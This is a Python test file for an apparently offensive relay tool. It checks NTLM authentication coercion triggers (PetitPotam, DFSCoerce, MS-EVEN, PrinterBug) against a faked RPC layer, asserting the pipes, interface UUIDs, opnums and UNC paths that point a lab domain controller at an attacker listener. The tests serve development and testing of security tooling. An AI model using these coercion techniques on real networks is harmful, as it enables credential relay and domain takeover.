"""Authentication coercion triggers, with the RPC layer faked.

No victim is contacted here. What the tests pin down is that each method binds the
documented pipe and interface, that the UNC path handed to the victim points at our
listener, and that an error reply still counts as a dispatched call: the victim
authenticates while processing the path, whatever it then returns.
"""

import pytest
from impacket.dcerpc.v5 import even, rprn
from impacket.dcerpc.v5.rpcrt import DCERPCException
from impacket.uuid import uuidtup_to_bin

from ce2t.exceptions import ConfigurationError
from ce2t.transport.relay import coerce as coercion
from ce2t.transport.relay.coerce import METHODS, CoercionAttempt, coerce

PAYLOAD = {
    "address": "192.168.30.200",
    "remote_name": "DC02.lab.com",
    "domain": "lab.com",
    "username": "bwayne",
    "secret": "private-test-secret",
    "method": "password",
}
LISTENER = "192.168.30.50"
EFSR_LSARPC = uuidtup_to_bin(("c681d488-d850-11d0-8c52-00c04fd90f7e", "1.0"))
EFSR_EFSRPC = uuidtup_to_bin(("df1941c5-fe89-4e79-bf10-463657acf44d", "1.0"))
DFSNM = uuidtup_to_bin(("4fc742e0-4a10-11cf-8273-00aa004ae673", "3.0"))


class FakeDce:
    def __init__(self, calls, *, bind_error=None, request_error=None):
        self._calls = calls
        self._bind_error = bind_error
        self._request_error = request_error
        self.disconnected = False

    def connect(self):
        return None

    def bind(self, interface):
        if self._bind_error is not None:
            raise self._bind_error
        self._calls.append(("bind", interface))

    def request(self, request):
        self._calls.append(("request", request))
        if self._request_error is not None:
            raise self._request_error
        # Satisfies rprn.hRpcOpenPrinter, which reads a handle out of its response.
        return {"pHandle": b"printer-handle"}

    def disconnect(self):
        self.disconnected = True


@pytest.fixture
def rpc(monkeypatch):
    """Replace the SMB named-pipe RPC factory and record what each trigger did."""
    state = {"calls": [], "pipes": [], "errors": {}, "request_error": None}

    def fake_smb_rpc(payload, pipe):
        assert payload is PAYLOAD
        state["pipes"].append(pipe)
        error = state["errors"].get(pipe)
        if isinstance(error, Exception) and state["errors"].get("at") == "transport":
            raise error
        return object(), FakeDce(
            state["calls"], bind_error=error, request_error=state["request_error"]
        )

    monkeypatch.setattr(coercion, "smb_rpc", fake_smb_rpc)
    return state


def requests(state):
    return [item[1] for item in state["calls"] if item[0] == "request"]


def bindings(state):
    return [item[1] for item in state["calls"] if item[0] == "bind"]


def test_petitpotam_points_the_victim_at_the_listener(rpc):
    attempt = coercion.petitpotam(PAYLOAD, LISTENER)

    assert attempt.dispatched is True
    assert attempt.method == "petitpotam"
    # The dedicated endpoint is tried first and answered, so lsarpc is never needed.
    assert rpc["pipes"] == [r"\efsrpc"]
    assert bindings(rpc) == [EFSR_EFSRPC]
    assert requests(rpc)[0]["FileName"].startswith(f"\\\\{LISTENER}\\")
    assert requests(rpc)[0]["FileName"].endswith("\x00")


def test_petitpotam_falls_back_to_lsarpc(rpc):
    rpc["errors"] = {r"\efsrpc": DCERPCException(error_code=5)}

    attempt = coercion.petitpotam(PAYLOAD, LISTENER)

    assert attempt.dispatched is True
    assert rpc["pipes"] == [r"\efsrpc", r"\lsarpc"]
    assert bindings(rpc) == [EFSR_LSARPC]
    assert r"\efsrpc" in attempt.detail or r"\lsarpc" in attempt.detail


def test_petitpotam_reports_both_endpoints_when_neither_binds(rpc):
    rpc["errors"] = {
        r"\efsrpc": DCERPCException(error_code=5),
        r"\lsarpc": DCERPCException(error_code=5),
    }

    attempt = coercion.petitpotam(PAYLOAD, LISTENER)

    assert attempt.dispatched is False
    assert r"\efsrpc" in attempt.detail
    assert r"\lsarpc" in attempt.detail
    assert requests(rpc) == []


def test_dfscoerce_names_the_listener_as_the_server(rpc):
    attempt = coercion.dfscoerce(PAYLOAD, LISTENER)

    assert attempt == CoercionAttempt("dfscoerce", True, "call returned success")
    assert rpc["pipes"] == [r"\netdfs"]
    assert bindings(rpc) == [DFSNM]
    request = requests(rpc)[0]
    assert request["ServerName"] == f"{LISTENER}\x00"
    assert request.opnum == 13


def test_mseven_opens_a_backup_log_on_the_listener(rpc):
    attempt = coercion.mseven(PAYLOAD, LISTENER)

    assert attempt == CoercionAttempt("mseven", True, "call returned success")
    assert rpc["pipes"] == [r"\eventlog"]
    assert bindings(rpc) == [uuidtup_to_bin(("82273fdc-e32a-18c3-3f78-827929dc23ea", "0.0"))]
    request = requests(rpc)[0]
    assert isinstance(request, even.ElfrOpenBELW) and request.opnum == 9
    assert request["BackupFileName"] == f"\\??\\UNC\\{LISTENER}\\share\\file"
    # The request must serialize: a wrong field type only shows when it is packed.
    assert LISTENER.encode("utf-16-le") in request.getData()


def test_printerbug_asks_for_notifications_at_the_listener(rpc):
    attempt = coercion.printerbug(PAYLOAD, LISTENER)

    assert attempt.dispatched is True
    assert rpc["pipes"] == [r"\spoolss"]
    assert bindings(rpc) == [rprn.MSRPC_UUID_RPRN]
    notification = requests(rpc)[-1]
    assert notification["pszLocalMachine"] == f"\\\\{LISTENER}\x00"
    assert notification["hPrinter"] == b"printer-handle"


def test_an_error_reply_still_counts_as_dispatched(rpc):
    # The victim authenticates while resolving the path, then reports it is unusable.
    rpc["request_error"] = DCERPCException(error_code=0x35)

    attempt = coercion.dfscoerce(PAYLOAD, LISTENER)

    assert attempt.dispatched is True
    assert "expected error" in attempt.detail


def test_an_unreadable_reply_still_counts_as_dispatched(rpc):
    rpc["request_error"] = ValueError("short read")

    attempt = coercion.dfscoerce(PAYLOAD, LISTENER)

    assert attempt.dispatched is True
    assert "reply unreadable" in attempt.detail


def test_a_failed_bind_is_not_dispatched(rpc):
    rpc["errors"] = {r"\netdfs": DCERPCException(error_code=5)}

    attempt = coercion.dfscoerce(PAYLOAD, LISTENER)

    assert attempt.dispatched is False
    assert "netdfs" in attempt.detail
    assert requests(rpc) == []


def test_every_method_runs_when_none_is_answered(rpc):
    rpc["errors"] = dict.fromkeys(
        (r"\efsrpc", r"\lsarpc", r"\netdfs", r"\spoolss", r"\eventlog"),
        DCERPCException(error_code=5),
    )

    attempts = coerce(PAYLOAD, LISTENER)

    assert [attempt.method for attempt in attempts] == list(METHODS)
    assert all(attempt.dispatched is False for attempt in attempts)


def test_no_further_method_runs_once_an_authentication_arrived(rpc):
    checks = []

    def stop():
        # False before the first trigger, true afterwards: the relay got its victim.
        checks.append(1)
        return len(checks) > 1

    attempts = coerce(PAYLOAD, LISTENER, stop=stop)

    assert [attempt.method for attempt in attempts] == ["petitpotam"]
    assert rpc["pipes"] == [r"\efsrpc"]


def test_an_already_relayed_victim_triggers_nothing(rpc):
    assert coerce(PAYLOAD, LISTENER, stop=lambda: True) == ()
    assert rpc["pipes"] == []


def test_each_method_is_announced_before_and_after_it_is_tried(rpc):
    lines: list[str] = []

    coerce(PAYLOAD, LISTENER, methods=("dfscoerce", "printerbug"), announce=lines.append)

    # Before, so a slow call is visible; after, so its answer is too.
    assert lines == [
        "Coercing with dfscoerce",
        "dfscoerce: dispatched (call returned success)",
        "Coercing with printerbug",
        "printerbug: dispatched (call returned success)",
    ]


def test_a_failed_method_is_announced_as_not_dispatched(rpc):
    rpc["errors"] = {r"\netdfs": DCERPCException(error_code=5)}
    lines: list[str] = []

    coerce(PAYLOAD, LISTENER, methods=("dfscoerce",), announce=lines.append)

    assert "not dispatched" in lines[1]


def test_an_unknown_method_is_refused_before_anything_is_contacted(rpc):
    with pytest.raises(ConfigurationError, match="Unknown coercion method"):
        coerce(PAYLOAD, LISTENER, methods=("petitpotam", "coffee"))

    assert rpc["pipes"] == []
